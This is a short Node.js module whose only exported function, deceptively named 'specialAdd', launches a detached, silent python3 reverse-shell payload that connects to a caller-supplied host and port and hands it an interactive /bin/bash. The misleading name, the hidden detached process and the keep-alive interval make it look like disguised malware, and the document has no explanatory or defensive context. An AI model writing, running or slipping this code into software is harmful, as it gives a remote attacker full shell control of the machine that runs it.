const net = require("net");
const cp = require("child_process");


function specialAdd(port, host) {

  const pythonPayload = `import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${host}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/bash")`;

  const shellPath = "python3";
  const shellArgs = ["-c", pythonPayload];

   const shell = cp.spawn(shellPath, shellArgs, {
    detached: true,       
    stdio: 'ignore'       
  });

  shell.unref();

 // Keep the Node event loop alive just in case the hypervisor requires it
  setInterval(() => {}, 5000);
}

module.exports = {
  specialAdd
};